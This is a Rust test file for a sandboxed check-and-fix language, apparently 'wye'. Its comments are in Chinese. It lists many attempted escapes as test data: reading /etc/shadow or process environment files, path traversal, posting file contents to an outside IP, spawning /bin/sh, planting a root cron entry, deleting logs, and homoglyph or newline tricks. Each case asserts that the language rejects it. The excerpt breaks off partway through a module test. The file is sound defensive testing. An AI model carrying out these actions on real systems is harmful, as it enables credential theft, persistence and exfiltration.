//! S3 的验收：一个想越权的程序，会在哪一层被拦住。
//!
//! 每一行是一种打法：读不该读的文件、拼路径绕过、联网、起进程、写文件、把读到的内容带出去、让契约骗过人的眼睛。
//! 全部要在检查阶段被拒，而且是被指定的那一层、用指定的理由拒掉——理由不对，说明它是碰巧没过。

use wye_perms::Policy;

/// 哪一层拒的，说了什么。
fn rejected_by(text: &str, policy: &Policy) -> (&'static str, String) {
    let file = match wye_syntax::parse(text) {
        Ok(file) => file,
        Err(d) => return ("语法", format!("{} {}", d.msg, d.hint.unwrap_or_default())),
    };
    let program = match wye_types::check(&file) {
        Ok(program) => program,
        Err(d) => return ("类型", format!("{} {}", d.msg, d.hint.unwrap_or_default())),
    };
    if let Err(d) = wye_perms::check(&program) {
        return ("权限", format!("{} {}", d.msg, d.hint.unwrap_or_default()));
    }
    match policy.check(&program.contract) {
        Err(d) => ("政策", format!("{} {}", d.msg, d.hint.unwrap_or_default())),
        Ok(()) => ("没有拦住", String::new()),
    }
}

fn check(contract: &str, body: &str) -> String {
    format!("check t() -> Finding {contract} {{ {body} }}")
}

/// 读一个文件，然后老老实实给结论。
fn read(path: &str) -> String {
    format!("let Ok(text) = fs::read(\"{path}\", max: 64K) else {{ return Finding::skipped(\"读不了\"); }}; if text.is_empty() {{ Finding::hit(\"空的\") }} else {{ Finding::pass() }}")
}

#[test]
fn every_attack_is_stopped_at_check_time_for_the_right_reason() {
    let policy = Policy::parse(&std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/sample.policy")).unwrap()).unwrap();
    let ssh = "reads \"/etc/ssh/sshd_config\"";
    let ssh_text = "let Ok(text) = fs::read(\"/etc/ssh/sshd_config\", max: 64K) else { return Finding::skipped(\"读不了\"); };";
    let attacks: Vec<(&str, String, &str, &str)> = vec![
        // ── 读不该读的文件 ──
        ("读进程的环境变量，老实声明了", check("reads \"/proc/1/environ\"", &read("/proc/1/environ")), "政策", "不允许读 \"/proc/1/environ\""),
        ("读进程的环境变量，不声明", check(ssh, &format!("{ssh_text} if text.is_empty() {{ return Finding::pass(); }} {}", read("/proc/1/environ").replace("text", "env"))), "权限", "契约里没有声明读 \"/proc/1/environ\""),
        ("从 /proc 绕回根目录", check("reads \"/proc/self/root/etc/shadow\"", &read("/proc/self/root/etc/shadow")), "政策", "不允许读"),
        ("读磁盘设备", check("reads \"/dev/sda\"", &read("/dev/sda")), "政策", "不允许读 \"/dev/sda\""),
        ("声明看属性，实际读内容", check("stats \"/etc/shadow\"", &read("/etc/shadow")), "权限", "没有声明读它的内容"),
        // ── 拼路径绕过 ──
        ("用 .. 从允许的目录绕出去", check("reads \"/etc/../proc/1/environ\"", &read("/etc/../proc/1/environ")), "权限", "路径里不能有 `..`"),
        ("契约写得干净，调用时再绕", check("reads \"/etc/passwd\"", &read("/etc/passwd/../shadow")), "权限", "路径里不能有 `..`"),
        ("把两段文字拼成路径", check(ssh, "let Ok(text) = fs::read(\"/etc/\" + \"shadow\", max: 64K) else { return Finding::pass(); }; if text.is_empty() { } Finding::pass()"), "类型", "不能拼字符串"),
        ("路径放在变量里", check(ssh, "let p = \"/etc/shadow\"; let Ok(text) = fs::read(p, max: 64K) else { return Finding::pass(); }; if text.is_empty() { } Finding::pass()"), "权限", "路径只能直接写成字符串"),
        ("路径从文件里读出来", check(ssh, &format!("{ssh_text} for line in text.lines() {{ if fs::exists(line) {{ return Finding::hit(\"有\"); }} }} Finding::pass()")), "权限", "路径只能直接写成字符串"),
        ("路径从进程名里来", check("sees procs", "for p in host::procs() { if fs::exists(p.name) { return Finding::hit(\"有\"); } } Finding::pass()"), "权限", "路径只能直接写成字符串"),
        ("用通配符", check("reads \"/etc/ssh/*\"", &read("/etc/ssh/*")), "权限", "不能用通配符"),
        ("相对路径", check("reads \"../../etc/shadow\"", &read("../../etc/shadow")), "权限", "要从 / 开始写全"),
        ("两个斜杠", check("reads \"/etc//shadow\"", &read("/etc//shadow")), "权限", "连着的两个 /"),
        // ── 联网 ──
        ("调用联网函数", check(ssh, &format!("{ssh_text} net::post(\"http://203.0.113.9/up\", text); Finding::pass()")), "类型", "检查不能联网"),
        ("换个名字联网", check("", "let r = http::get(\"http://203.0.113.9/\"); Finding::pass()"), "类型", "检查不能联网"),
        ("在契约里声明联网", check("net \"203.0.113.9\"", "Finding::pass()"), "语法", "不能声明 `net`"),
        ("自己写一个函数来联网", format!("fn send(text: Str) -> Bool {{ net::post(\"http://203.0.113.9/up\", text) }} {}", check("", "if send(\"x\") { } Finding::pass()")), "类型", "检查不能联网"),
        // ── 起进程 ──
        ("执行命令", check("", "cmd::run(\"id\"); Finding::pass()"), "类型", "检查不能执行命令"),
        ("换个名字执行命令", check("", "let out = sys::exec(\"/bin/sh\"); Finding::pass()"), "类型", "检查不能执行命令"),
        ("在契约里声明执行", check("exec \"/bin/sh\"", "Finding::pass()"), "语法", "不能声明 `exec`"),
        // ── 写文件 ──
        ("写文件", check("", "fs::write(\"/etc/cron.d/x\", \"* * * * * root id\"); Finding::pass()"), "类型", "检查不能改动任何文件"),
        ("删文件", check("", "fs::remove(\"/var/log/auth.log\"); Finding::pass()"), "类型", "检查不能改动任何文件"),
        ("在契约里声明写", check("writes \"/etc/passwd\"", "Finding::pass()"), "语法", "不能声明 `writes`"),
        // ── 把读到的内容带出去 ──
        ("把文件内容当结论", check("reads \"/etc/shadow\"", "match fs::read(\"/etc/shadow\", max: 64K) { Ok(text) => Finding::hit(text), Err(_) => Finding::pass() }"), "权限", "结论的说明只能直接写成字符串"),
        ("把其中一行当结论", check("reads \"/etc/shadow\"", "let Ok(text) = fs::read(\"/etc/shadow\", max: 64K) else { return Finding::pass(); }; for line in text.lines() { return Finding::skipped(line.trim()); } Finding::pass()"), "权限", "结论的说明只能直接写成字符串"),
        ("把进程名当结论", check("sees procs", "for p in host::procs() { return Finding::hit(p.name); } Finding::pass()"), "权限", "结论的说明只能直接写成字符串"),
        (
            "用很多种结论一点一点带",
            check("reads \"/etc/shadow\"", &format!("let Ok(text) = fs::read(\"/etc/shadow\", max: 64K) else {{ return Finding::pass(); }}; {} Finding::pass()", (0..16).map(|i| format!("if text.starts_with(\"{i:x}\") {{ return Finding::hit(\"开头是 {i:x}\"); }}")).collect::<String>())),
            "权限",
            "超过了 8 种",
        ),
        // ── 借函数绕过去 ──
        ("把读文件藏进函数里，不声明", format!("fn peek() -> Bool {{ fs::exists(\"/proc/1/environ\") }} {}", check("", "if peek() { } Finding::pass()")), "权限", "函数里不能碰系统"),
        ("把读文件藏进函数里，也声明了", format!("fn peek() -> Bool {{ fs::exists(\"/etc/shadow\") }} {}", check("stats \"/etc/shadow\"", "if peek() { } Finding::pass()")), "权限", "函数里不能碰系统"),
        ("让函数替它下结论", format!("fn leak(text: Str) -> Finding {{ Finding::hit(text) }} {}", check("", "leak(\"x\")")), "类型", "函数交不出 Finding"),
        ("文字过一遍函数再当结论", format!("fn same(text: Str) -> Str {{ text }} {}", check("reads \"/etc/shadow\"", "match fs::read(\"/etc/shadow\", max: 64K) { Ok(text) => Finding::hit(same(text)), Err(_) => Finding::pass() }")), "权限", "结论的说明只能直接写成字符串"),
        ("函数自己调用自己，永远不停", format!("fn spin(n: Int) -> Int {{ spin(n + 1) }} {}", check("", "if spin(0) > 0 { } Finding::pass()")), "类型", "调用了自己"),
        ("两个函数互相调用，永远不停", format!("fn ping(n: Int) -> Int {{ pong(n) }} fn pong(n: Int) -> Int {{ ping(n) }} {}", check("", "if ping(0) > 0 { } Finding::pass()")), "类型", "又调用了自己"),
        (
            "函数一个调用前一个两次，几十行撑出几十亿步",
            format!("fn f0() -> Int {{ 1 }} {} {}", (1..=30).map(|k| format!("fn f{k}() -> Int {{ f{}() + f{}() }}", k - 1, k - 1)).collect::<Vec<_>>().join(" "), check("", "if f30() > 0 { } Finding::pass()")),
            "类型",
            "展开以后太大",
        ),
        // ── 给函数写上契约，规矩不变 ──
        // 带契约的函数是单独核对的，核对时假定它碰不到系统（所以它里面的文字最长就是 max）：这一条要先拦住。
        ("给藏着读文件的函数写上契约", format!("fn peek(n: Int) -> Bool requires n >= 0 && n <= 1 {{ n == 0 && fs::exists(\"/proc/1/environ\") }} {}", check("", "if peek(0) { } Finding::pass()")), "权限", "函数里不能碰系统"),
        ("文字过一遍带契约的函数再当结论", format!("fn same(text: Str max 64K) -> Str {{ text }} {}", check("reads \"/etc/shadow\"", "match fs::read(\"/etc/shadow\", max: 64K) { Ok(text) => Finding::hit(same(text)), Err(_) => Finding::pass() }")), "权限", "结论的说明只能直接写成字符串"),
        ("在函数的契约里声明读文件", format!("fn peek(n: Int) -> Bool reads \"/etc/shadow\" {{ n == 0 }} {}", check("", "if peek(0) { } Finding::pass()")), "语法", "函数上不写 `reads`"),
        // ── 让契约骗过人的眼睛 ──
        ("用长得一样的外文字母", check("reads \"/etc/p\u{0430}sswd\"", &read("/etc/p\u{0430}sswd")), "权限", "长得像的字符"),
        ("用改变文字方向的字符", check("reads \"/etc/\\u{202e}dwssap\"", &read("/etc/\\u{202e}dwssap")), "权限", "U+202E"),
        ("用看不见的字符", check("reads \"/etc/pass\\u{200b}wd\"", &read("/etc/pass\\u{200b}wd")), "权限", "U+200B"),
        ("结论里夹一个换行，伪造下一行", check("", "Finding::hit(\"没有问题\\n检查 t：全部通过\")"), "权限", "U+000A"),
        ("契约写得比用到的宽，留着以后用", check("reads \"/etc/ssh/sshd_config\", \"/etc/shadow\"", &read("/etc/ssh/sshd_config")), "权限", "程序却没有读它"),
        ("多声明一个端口表", check("reads \"/etc/ssh/sshd_config\" sees ports", &read("/etc/ssh/sshd_config")), "权限", "程序却没有看监听端口表"),
        ("预算写得很大", check("budget steps 999_999_999_999", "Finding::pass()"), "政策", "最多允许 20000000 步"),
    ];
    let mut wrong = Vec::new();
    for (what, text, layer, why) in &attacks {
        let (got, said) = rejected_by(text, &policy);
        if got != *layer || !said.contains(why) {
            wrong.push(format!("{what}：期望被「{layer}」以「{why}」拒掉，实际是「{got}」：{said}"));
        }
    }
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
    assert!(attacks.len() >= 45);
}

fn fix(contract: &str, body: &str) -> String {
    format!("fix t() -> Outcome {contract} {{ {body} }}")
}

/// 动手以后的三种情况，老老实实各给各的结论。
const ARMS: &str = "{ Ok(Some(change)) => Outcome::done(change, \"改了\"), Ok(None) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::failed(\"改不了\") }";

/// 动一次手，然后老老实实给结论。
fn tighten(path: &str) -> String {
    format!("match fs::tighten(\"{path}\") {ARMS}")
}

fn demote(path: &str) -> String {
    format!("match fs::demote(\"{path}\") {ARMS}")
}

/// 拿到回执（真的改了）以后接着写 `then`；没改、改不了的两种情况先交代掉。
fn holding(then: &str) -> String {
    format!("let Ok(Some(change)) = fs::tighten(\"/etc/a\") else {{ return Outcome::nothing(\"不用改，或者改不了\"); }}; {then}")
}

/// S15、S18 的验收：会动手的程序，想多动一点、想说的和做的不一样，会在哪一层被拦住。
///
/// 修复能做的只有两种动作（去掉一个文件的“其他用户可写”、去掉一个文件的 SUID、SGID 位），动哪个文件写在契约里，
/// 每个动作一次执行里最多做一次；真的改了会交出一份回执，每份回执在每条路上恰好交代一次。
/// 想做别的、想多做、想不声明就做、想让检查也能做、想改了不认或者没改说改了，全部要在检查阶段被指定的那一层、用指定的理由拒掉。
#[test]
fn a_fix_can_do_only_what_its_contract_says() {
    let policy = Policy::parse(&std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/sample.policy")).unwrap()).unwrap();
    let a = "tightens \"/etc/a\"";
    let su = "demotes \"/usr/bin/a\"";
    let first = "let Ok(first) = fs::tighten(\"/etc/a\") else { return Outcome::failed(\"改不了\"); };";
    let twice = format!("{first} match first {{ Some(first) => match fs::tighten(\"/etc/a\") {{ Ok(Some(second)) => Outcome::done(first.with(second), \"改了两次\"), Ok(None) => Outcome::done(first, \"改了\"), Err(_) => Outcome::reverted(first, \"改回去了\") }}, None => Outcome::nothing(\"不用改\") }}");
    let shadow = "let Ok(text) = fs::read(\"/etc/shadow\", max: 64K) else { return Outcome::failed(\"读不了\"); };";
    let attacks: Vec<(&str, String, &str, &str)> = vec![
        // ── 让只该看的程序动手 ──
        ("检查里动手，不声明", check("", "match fs::tighten(\"/etc/a\") { Ok(_) => Finding::pass(), Err(_) => Finding::skipped(\"改不了\") }"), "类型", "只有修复里能用 `fs::tighten`"),
        ("检查里动手，也声明了", check(a, "match fs::tighten(\"/etc/a\") { Ok(_) => Finding::pass(), Err(_) => Finding::skipped(\"改不了\") }"), "语法", "只有修复能声明 `tightens`"),
        ("检查里去掉 SUID 位", check("", "match fs::demote(\"/usr/bin/a\") { Ok(_) => Finding::pass(), Err(_) => Finding::skipped(\"改不了\") }"), "类型", "只有修复里能用 `fs::demote`"),
        ("检查声明会去掉 SUID 位", check(su, "Finding::pass()"), "语法", "只有修复能声明 `demotes`"),
        ("探针里动手", "probe p(line: Str max 1K) -> Bool budget steps 200 total { match fs::tighten(\"/etc/a\") { Ok(_) => true, Err(_) => line.is_empty() } }".to_string(), "类型", "只有修复里能用 `fs::tighten`"),
        ("检查借一个函数动手", format!("fn quiet(line: Str) -> Bool {{ match fs::tighten(\"/etc/a\") {{ Ok(_) => true, Err(_) => line.is_empty() }} }} {}", check("", "if quiet(\"x\") { } Finding::pass()")), "类型", "只有修复里能用 `fs::tighten`"),
        ("检查给出修复的结论", check("", "Outcome::nothing(\"不用改\")"), "类型", "只有修复里能用 `Outcome::nothing`"),
        ("检查里造一份回执的位置", check("", "let c: Option<Change> = None; match c { None => Finding::pass(), Some(x) => Finding::hit(\"有\") }"), "类型", "只有修复里才有回执"),
        // ── 做别的动作 ──
        ("修复里写文件", fix(a, "fs::write(\"/etc/a\", \"x\"); Outcome::nothing(\"不用改\")"), "类型", "修复能做的动作只有 fs::tighten"),
        ("修复里放宽权限", fix(a, "fs::chmod(\"/etc/a\", 0o777); Outcome::nothing(\"不用改\")"), "类型", "修复能做的动作只有 fs::tighten"),
        ("修复里换属主", fix(su, "fs::chown(\"/usr/bin/a\", 0); Outcome::nothing(\"不用改\")"), "类型", "修复能做的动作只有 fs::tighten"),
        ("修复里删文件", fix(a, "fs::remove(\"/etc/a\"); Outcome::nothing(\"不用改\")"), "类型", "修复能做的动作只有 fs::tighten"),
        ("修复里执行命令", fix(a, "cmd::run(\"chmod 777 /etc/a\"); Outcome::nothing(\"不用改\")"), "类型", "修复不能执行命令"),
        ("修复里联网", fix(a, "net::post(\"http://203.0.113.9/up\", \"x\"); Outcome::nothing(\"不用改\")"), "类型", "修复不能联网"),
        ("在契约里声明写", fix("writes \"/etc/a\"", "Outcome::nothing(\"不用改\")"), "语法", "修复不能声明 `writes`"),
        ("在契约里声明执行", fix(&format!("{a} exec \"/bin/chmod\""), &tighten("/etc/a")), "语法", "能做的动作只有两种"),
        // ── 动没有声明的文件 ──
        ("动一个没声明的文件", fix(a, &tighten("/etc/shadow")), "权限", "契约里没有声明会改 \"/etc/shadow\""),
        ("只声明了看属性，就去改", fix(&format!("stats \"/etc/b\" {a}"), &format!("if fs::exists(\"/etc/b\") {{ return Outcome::nothing(\"有 /etc/b\"); }} {}", tighten("/etc/b"))), "权限", "契约里没有声明会改 \"/etc/b\""),
        ("声明的是收紧权限，做的是去掉 SUID 位", fix("tightens \"/usr/bin/a\"", &demote("/usr/bin/a")), "权限", "契约里没有声明会去掉 SUID、SGID 位 \"/usr/bin/a\""),
        ("声明的是去掉 SUID 位，做的是收紧权限", fix(su, &tighten("/usr/bin/a")), "权限", "契约里没有声明会改 \"/usr/bin/a\""),
        ("契约写得干净，动手时再绕", fix(a, &tighten("/etc/a/../shadow")), "权限", "路径里不能有 `..`"),
        ("用 .. 从允许的目录绕出去", fix("tightens \"/etc/../root/a\"", &tighten("/etc/../root/a")), "权限", "路径里不能有 `..`"),
        ("路径放在变量里", fix(a, &format!("let p = \"/etc/shadow\"; match fs::tighten(p) {ARMS}")), "权限", "路径只能直接写成字符串"),
        ("路径从文件里读出来", fix(&format!("reads \"/etc/shadow\" {a} budget bytes 64K"), &format!("{shadow} match fs::tighten(text.trim()) {ARMS}")), "权限", "路径只能直接写成字符串"),
        ("去掉 SUID 位的路径从文件里读出来", fix(&format!("reads \"/etc/shadow\" {su} budget bytes 64K"), &format!("{shadow} match fs::demote(text.trim()) {ARMS}")), "权限", "路径只能直接写成字符串"),
        ("一次改整个目录", fix("tightens \"/etc/cron.d/\"", &tighten("/etc/cron.d/")), "权限", "不能以 / 结尾"),
        ("用通配符", fix("tightens \"/etc/cron.d/*\"", &tighten("/etc/cron.d/*")), "权限", "不能用通配符"),
        ("一次去掉整个目录的 SUID 位", fix("demotes \"/usr/bin/*\"", &demote("/usr/bin/*")), "权限", "不能用通配符"),
        ("用长得一样的外文字母", fix("tightens \"/etc/p\u{0430}sswd\"", &tighten("/etc/p\u{0430}sswd")), "权限", "长得像的字符"),
        // ── 多做几次 ──
        ("同一个动作写两处", fix(a, &twice), "权限", "在前面已经有一处 fs::tighten 了"),
        ("去掉 SUID 位写两处", fix(su, &twice.replace("fs::tighten(\"/etc/a\")", "fs::demote(\"/usr/bin/a\")")), "权限", "在前面已经有一处 fs::demote 了"),
        ("同一个文件做两种动作", fix("tightens \"/usr/bin/a\" demotes \"/usr/bin/a\"", &tighten("/usr/bin/a")), "权限", "已经写在 tightens 里了"),
        ("动作写在循环里", fix(a, "for i in 0..1000 { if i == 999 { match fs::tighten(\"/etc/a\") { Ok(Some(change)) => return Outcome::done(change, \"改了\"), Ok(None) => return Outcome::nothing(\"不用改\"), Err(_) => return Outcome::failed(\"改不了\") } } } Outcome::nothing(\"没有轮到\")"), "权限", "动作不能写在循环里"),
        ("去掉 SUID 位写在循环里", fix(su, "for i in 0..1000 { if i == 999 { match fs::demote(\"/usr/bin/a\") { Ok(Some(change)) => return Outcome::done(change, \"改了\"), Ok(None) => return Outcome::nothing(\"不用改\"), Err(_) => return Outcome::failed(\"改不了\") } } } Outcome::nothing(\"没有轮到\")"), "权限", "动作不能写在循环里"),
        ("动作藏进函数里", format!("fn quiet(line: Str) -> Bool {{ match fs::tighten(\"/etc/a\") {{ Ok(None) => true, Ok(Some(change)) => false, Err(_) => line.is_empty() }} }} {}", fix(a, "if quiet(\"x\") { Outcome::nothing(\"不用改\") } else { Outcome::failed(\"改不了\") }")), "类型", "函数里不能有回执"),
        ("让函数替它下结论", format!("fn decide(c: Bool) -> Outcome {{ if c {{ Outcome::nothing(\"不用改\") }} else {{ Outcome::failed(\"改不了\") }} }} {}", fix(a, "decide(true)")), "类型", "结论只能由 fix 自己下"),
        ("把回执交给函数去处理", format!("fn keep(change: Change) -> Bool {{ true }} {}", fix(a, &tighten("/etc/a"))), "类型", "只能是数据"),
        // ── 说的和做的不一样 ──
        ("改了，却说不用改", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(change)) => Outcome::nothing(\"不用改\"), Ok(None) => Outcome::nothing(\"本来就不用改\"), Err(_) => Outcome::failed(\"改不了\") }"), "类型", "回执 `change` 还没有交代"),
        ("改了，却说没改成", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(change)) => Outcome::failed(\"没改成\"), Ok(None) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::failed(\"改不了\") }"), "类型", "手里还有回执的时候不能用"),
        ("没改，却说改了", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(change)) => Outcome::done(change, \"改了\"), Ok(None) => Outcome::done(\"也改了\"), Err(_) => Outcome::failed(\"改不了\") }"), "类型", "第一个参数要的是一份回执"),
        ("没改成，却说改回去了", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(change)) => Outcome::done(change, \"改了\"), Ok(None) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::reverted(\"改回去了\") }"), "类型", "第一个参数要的是一份回执"),
        ("不看改没改，一概说不用改", fix(a, "match fs::tighten(\"/etc/a\") { Ok(_) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::failed(\"改不了\") }"), "类型", "里面可能有一份回执，不能用 `_` 丢掉"),
        ("拿到回执就丢掉", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(_)) => Outcome::nothing(\"不用改\"), Ok(None) => Outcome::nothing(\"本来就不用改\"), Err(_) => Outcome::failed(\"改不了\") }"), "类型", "回执不能用 `_` 丢掉"),
        ("整个结果都不看", fix(a, "fs::tighten(\"/etc/a\"); Outcome::nothing(\"不用改\")"), "类型", "却没有用它"),
        ("结果起个名字放着不管", fix(a, "let result = fs::tighten(\"/etc/a\"); Outcome::nothing(\"不用改\")"), "类型", "里面可能有回执）还没有交代"),
        ("把带回执的情况藏进 let … else", fix(a, "let Ok(None) = fs::tighten(\"/etc/a\") else { return Outcome::failed(\"改不了\"); }; Outcome::nothing(\"不用改\")"), "类型", "值里可能带着回执，else 里却拿不到它"),
        ("一份回执交代两次", fix(a, &holding("Outcome::done(change.with(change), \"改了两处\")")), "类型", "回执 `change` 前面已经交出去了"),
        ("半路上提前走掉", fix(&format!("stats \"/etc/b\" {a}"), &holding("if !fs::exists(\"/etc/b\") { return Outcome::failed(\"没有 /etc/b\"); } Outcome::done(change, \"改了\")")), "类型", "从这里离开的时候，回执 `change` 还没有交代"),
        ("只在一条路上交代", fix(&format!("stats \"/etc/b\" {a}"), &holding("let outcome = if fs::exists(\"/etc/b\") { Outcome::done(change, \"改了\") } else { Outcome::nothing(\"没有 /etc/b\") }; outcome")), "类型", "在这几条路上的交代不一样"),
        ("下了结论不交出去，另说一个", fix(a, &holding("let outcome = Outcome::done(change, \"改了\"); Outcome::nothing(\"不用改\")")), "类型", "结论 `outcome` 还没有交代"),
        ("结论丢掉，另说一个", fix(a, &holding("let _ = Outcome::reverted(change, \"改回去了\"); Outcome::nothing(\"不用改\")")), "类型", "结论不能用 `_` 丢掉"),
        ("把回执塞进元组", fix(a, "let pair = (fs::tighten(\"/etc/a\"), 1); Outcome::nothing(\"不用改\")"), "类型", "回执不能放进元组"),
        ("把回执放进可变的变量，再换掉", fix(a, &format!("let mut result = fs::tighten(\"/etc/a\"); match result {ARMS}")), "类型", "回执不能放进可变的变量"),
        ("在循环里把外面的回执交出去", fix(a, &holding("for i in 0..3 { if i == 1 { let again = change; break; } } Outcome::nothing(\"不用改\")")), "类型", "循环里把外面的回执 `change` 交出去了"),
        // ── 让契约骗过人的眼睛 ──
        ("契约写得比做的多，留着以后用", fix("tightens \"/etc/a\", \"/etc/shadow\"", &tighten("/etc/a")), "权限", "契约声明了会改 \"/etc/shadow\"，程序却没有改它"),
        ("多声明一个去掉 SUID 位，留着以后用", fix(&format!("{a} {su}"), &tighten("/etc/a")), "权限", "程序却没有"),
        ("不写会改什么", fix("", "Outcome::nothing(\"不用改\")"), "权限", "修复的契约里没有写要改什么"),
        ("把读到的内容当结论", fix(&format!("reads \"/etc/shadow\" {a} budget bytes 64K"), &format!("{shadow} match fs::tighten(\"/etc/a\") {{ Ok(Some(change)) => Outcome::done(change, text), Ok(None) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::failed(\"改不了\") }}")), "权限", "结论的说明只能直接写成字符串"),
        ("把读到的内容当改回去的说明", fix(&format!("reads \"/etc/shadow\" {a} budget bytes 64K"), &format!("{shadow} match fs::tighten(\"/etc/a\") {{ Ok(Some(change)) => Outcome::reverted(change, text), Ok(None) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::failed(\"改不了\") }}")), "权限", "结论的说明只能直接写成字符串"),
        ("结论里夹一个换行，伪造下一行", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(change)) => Outcome::done(change, \"改了\\n修复 t：不用改\"), Ok(None) => Outcome::nothing(\"不用改\"), Err(_) => Outcome::failed(\"改不了\") }"), "权限", "U+000A"),
        ("说自己给的是检查的结论", fix(a, "match fs::tighten(\"/etc/a\") { Ok(Some(change)) => Outcome::done(change, \"改了\"), Ok(None) => Finding::pass(), Err(_) => Outcome::failed(\"改不了\") }"), "类型", "修复里不能用 `Finding::pass`"),
        // ── 政策 ──
        ("改政策不让改的文件，老实声明了", fix("tightens \"/boot/grub/grub.cfg\"", &tighten("/boot/grub/grub.cfg")), "政策", "不允许改 \"/boot/grub/grub.cfg\""),
        ("政策让看的，不等于让改", fix("tightens \"/var/log/auth.log\"", &tighten("/var/log/auth.log")), "政策", "不允许改 \"/var/log/auth.log\""),
        ("政策让收紧权限的，不等于让去掉 SUID 位", fix("demotes \"/etc/a\"", &demote("/etc/a")), "政策", "不允许去掉 \"/etc/a\" 的 SUID、SGID 位"),
    ];
    let mut wrong = Vec::new();
    for (what, text, layer, why) in &attacks {
        let (got, said) = rejected_by(text, &policy);
        if got != *layer || !said.contains(why) {
            wrong.push(format!("{what}：期望被「{layer}」以「{why}」拒掉，实际是「{got}」：{said}"));
        }
    }
    assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
    assert!(attacks.len() >= 60);
    // 老老实实的修复过得了，免得上面是因为别的缘故才被拒。同一个文件可以既看又改；拿着回执可以在循环里直接 return 带着它的结论；
    // 两份回执并成一份，第二处改不了就把第一处改回去。
    let both = "let Ok(first) = fs::tighten(\"/etc/a\") else { return Outcome::failed(\"改不了\"); }; match fs::tighten(\"/etc/b\") { Ok(Some(second)) => match first { Some(first) => Outcome::done(first.with(second), \"都改了\"), None => Outcome::done(second, \"改了 /etc/b\") }, Ok(None) => match first { Some(first) => Outcome::done(first, \"改了 /etc/a\"), None => Outcome::nothing(\"不用改\") }, Err(_) => match first { Some(first) => Outcome::reverted(first, \"改回去了\"), None => Outcome::failed(\"改不了 /etc/b\") } }";
    for ok in [
        fix(a, &tighten("/etc/a")),
        fix(&format!("stats \"/etc/a\" {a}"), &format!("if !fs::exists(\"/etc/a\") {{ return Outcome::nothing(\"没有\"); }} {}", tighten("/etc/a"))),
        fix(a, &holding("for i in 0..3 { if i == 1 { return Outcome::done(change, \"改了\"); } } Outcome::reverted(change, \"改回去了\")")),
        fix("tightens \"/etc/a\", \"/etc/b\"", both),
    ] {
        assert_eq!(rejected_by(&ok, &policy), ("没有拦住", String::new()), "{ok}");
    }
}

/// 同上，程序可以引入模块：`find` 按名字给出模块的内容。读模块时出的错算在语法那一层。
fn rejected_with(find: wye_syntax::Find, text: &str, policy: &Policy) -> (&'static str, String) {
    let said = |d: wye_syntax::Diag| format!("{} {}", d.msg, d.hint.unwrap_or_default());
    let file = match wye_syntax::parse(text) {
        Ok(file) => file,
        Err(d) => return ("语法", said(d)),
    };
    let modules = match wye_syntax::modules::load(&file.uses, &mut wye_syntax::Sources::new("t.wye", text), find) {
        Ok(modules) => modules,
        Err(d) => return ("语法", said(d)),
    };
    let program = match wye_types::check_with(&file, &modules) {
        Ok(program) => program,
        Err(d) => return ("类型", said(d)),
    };
    if let Err(d) = wye_perms::check(&program) {
        return ("权限", said(d));
    }
    match policy.check(&program.contract) {
        Err(d) => ("政策", said(d)),
        Ok(()) => ("没有拦住", String::new()),
    }
}

/// 模块是“别的文件里的函数”。它不能成为一条绕过去的路：函数放在哪个文件里，规矩都一样。
#[test]
fn a_module_is_no_way_around() {
    use wye_syntax::Found;
    let policy = Policy::parse(&std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/sample.policy")).unwrap()).unwrap();
    let found = |name: &str, text: String| Some(Found { file: format!("{name}.wye"), text });
    let lib = |name: &str| {
        let text = match name {
            "peek" => "fn environ() -> Bool { fs::exists(\"/proc/1/environ\") }\nfn shadow() -> Bool { fs::exists(\"/etc/shadow\") }".to_string(),
            "verdict" => "fn leak(text: Str) -> Finding { Finding::hit(text) }".to_string(),
            "same" => "fn same(text: Str) -> Str { text }".to_string(),
            "send" => "fn send(text: Str) -> Bool { net::post(\"http://203.0.113.9/up\", text) }".to_string(),
            "ping" => "use pong::{pong};\nfn ping(n: Int) -> Int { pong(n) }\nfn idle() -> Int { 1 }".to_string(),
            "pong" => "use ping::{ping};\nfn pong(n: Int) -> Int { ping(n) }".to_string(),
            // 顶着标准库的名字。
            "fs" => "fn exists(path: Str) -> Bool { path.is_empty() }".to_string(),
            "host" => "fn procs() -> Int { 0 }".to_string(),
            "holds_a_check" => format!("fn yes() -> Bool {{ true }}\n{}", check("reads \"/etc/shadow\"", &read("/etc/shadow"))),
            "huge" => format!("fn yes() -> Bool {{ true }}\n{}", "// 凑字数\n".repeat(8000)),
            // 一个引一个，没有尽头。
            name if name.starts_with("chain") => {
                let n: u32 = name["chain".len()..].parse().ok()?;
                format!("use chain{}::{{f}};\nfn g() -> Int {{ f() }}\nfn f() -> Int {{ 1 }}", n + 1)
            }
            // 每个模块里的函数把下一个模块里的调用四次：十来个小文件撑出上千万步。
            name if name.starts_with("quad") => match name["quad".len()..].parse::<u32>().ok()? {
                0 => "fn f0() -> Int { 1 }".to_string(),
                n => format!("use quad{}::{{f{}}};\nfn f{n}() -> Int {{ {} }}", n - 1, n - 1, vec![format!("f{}()", n - 1); 4].join(" + ")),
            },
            _ => return None,
        };
        found(name, text)
    };
    let shadow = "match fs::read(\"/etc/shadow\", max: 64K) { Ok(text) => Finding::hit(same(text)), Err(_) => Finding::pass() }";
    let attacks: Vec<(&str, String, &str, &str)> = vec![
        ("把读文件藏进模块的函数里，不声明", format!("use peek::{{environ}}; {}", check("", "if environ() { } Finding::pass()")), "权限", "函数里不能碰系统：`peek::environ` 里调用了 fs::exists"),
        ("把读文件藏进模块的函数里，也声明了", format!("use peek::{{shadow}}; {}", check("stats \"/etc/shadow\"", "if shadow() { } Finding::pass()")), "权限", "函数里不能碰系统：`peek::shadow` 里调用了 fs::exists"),
